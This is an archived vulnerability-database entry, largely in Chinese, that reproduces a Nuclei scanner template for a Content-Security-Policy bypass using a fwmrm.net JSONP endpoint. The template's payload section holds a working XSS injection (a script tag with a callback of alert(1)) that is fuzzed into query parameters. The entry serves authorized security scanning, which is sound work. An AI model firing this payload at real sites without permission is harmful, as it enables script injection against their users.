---
title: 'fwmrm-csp-bypass: Content-Security-Policy Bypass - FWM RM'
cve: ''
severity: 中危
type: ''
vendor: ''
product: fwmrm
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/fwmrm-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/JkLasZvcnhCSGxbPHPzcLg0OV0JMfvaTgOajHY-QdvxbgFi-_D_fphdwWBkCmdJYNVFqjia61GGYZGLPR_UGZkMc0U7TIjmO5EiBQCzR
references:
- https://github.com/GangGreenTemperTatum/csp-auditor/blob/main/data/csp-bypass-data.tsv
- https://nuclei-templates.com/vulnerability/dast/
- https://cspbypass.com/
- https://github.com/renniepak/CSPBypass
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
---

# fwmrm-csp-bypass: Content-Security-Policy Bypass - FWM RM

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JkLasZvcnhCSGxbPHPzcLg0OV0JMfvaTgOajHY-QdvxbgFi-_D_fphdwWBkCmdJYNVFqjia61GGYZGLPR_UGZkMc0U7TIjmO5EiBQCzR) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：fwmrm
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: fwmrm-csp-bypass

info:
  name: Content-Security-Policy Bypass - FWM RM
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,fwmrm,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "fwmrm.net"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: fwmrm_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://7b936.v.fwmrm.net/ad/g/1?nw=1&csid=1&resp=json&cbfn=alert(1)-"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "fwmrm_csp_xss == true"
# digest: 4a0a00473045022100b2811ebb4246cbac66e4ba7d0a5f589e334e9d3292ccc34d69a73d346b21df1d0220154e6fe8ab8a3c7963fbd34fb7163372789d9702255191b5290351bada891091:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_fwmrm-csp-bypass-content-security-policy-bypass-fwm-rm.yaml`](../../pocs/2025/2025_fwmrm-csp-bypass-content-security-policy-bypass-fwm-rm.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/fwmrm-csp-bypass.yaml
- https://github.com/GangGreenTemperTatum/csp-auditor/blob/main/data/csp-bypass-data.tsv
- https://nuclei-templates.com/vulnerability/dast/
- https://cspbypass.com/
- https://github.com/renniepak/CSPBypass
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
